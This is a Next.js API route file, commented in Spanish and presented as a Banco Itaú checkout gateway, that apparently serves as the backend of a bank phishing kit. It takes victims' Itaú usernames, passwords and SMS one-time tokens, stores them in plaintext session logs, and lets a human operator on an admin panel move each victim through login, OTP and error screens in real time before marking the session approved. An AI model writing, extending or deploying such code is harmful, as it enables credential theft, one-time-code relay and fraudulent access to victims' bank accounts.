import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type ItauFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      user?: string;
      pass?: string;
      token?: string;
      otp?: string;
      nextState?: ItauFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Itaú - Estado Flujo",
          value: nextState,
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `ITAU_STATE_${nextState}`,
        `Operador cambió estado Itaú a: ${nextState}`,
        { nextState, banco: "Banco Itaú (a4c81f2e)" }
      );

      // Si la acción es finalizar, aprobar la sesión automáticamente
      if (nextState === "FINISH" && updated) {
        await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "Aprobado por operador desde pasarela Banco Itaú",
          "operador_admin"
        );
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: nextState,
        status: updated?.status,
      });
    }

    // 2. Cliente envía Credenciales de Login (Usuario + Clave)
    if (body.action === "login") {
      const user = body.user?.trim();
      const pass = body.pass?.trim();

      if (!user || !pass) {
        return NextResponse.json(
          { error: "Usuario y contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Itaú - Usuario",
          value: user,
        },
        {
          label: "Itaú - Clave",
          value: pass,
        },
        {
          label: "Itaú - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "ITAU_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Banco Itaú: ${user}`,
        {
          user,
          pass,
          banco: "Banco Itaú (a4c81f2e)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    // 3. Cliente envía Código Token / Dinámica (SMS)
    if (body.action === "otp") {
      const tokenCode = (body.token || body.otp || "").trim();

      if (!tokenCode) {
        return NextResponse.json(
          { error: "El código de seguridad es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Itaú - Código Token (SMS)",
          value: tokenCode,
        },
        {
          label: "Itaú - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "ITAU_TOKEN_SUBMITTED",
        `Cliente ingresó Token Banco Itaú: ${tokenCode}`,
        {
          token: tokenCode,
          banco: "Banco Itaú (a4c81f2e)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    return NextResponse.json({ error: "Acción no reconocida." }, { status: 400 });
  } catch (error) {
    console.error("Error en /api/test/a4c81f2e:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let sessionId = searchParams.get("sessionId")?.trim();

    if (!sessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      sessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const stateDetail = session.result?.details?.find(
      (d) => d.label === "Itaú - Estado Flujo"
    );

    const flowState = stateDetail?.value || "LOGIN";

    return NextResponse.json({
      sessionId: session.sessionId,
      status: session.status,
      flowState,
    });
  } catch (error) {
    console.error("Error en GET /api/test/a4c81f2e:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}
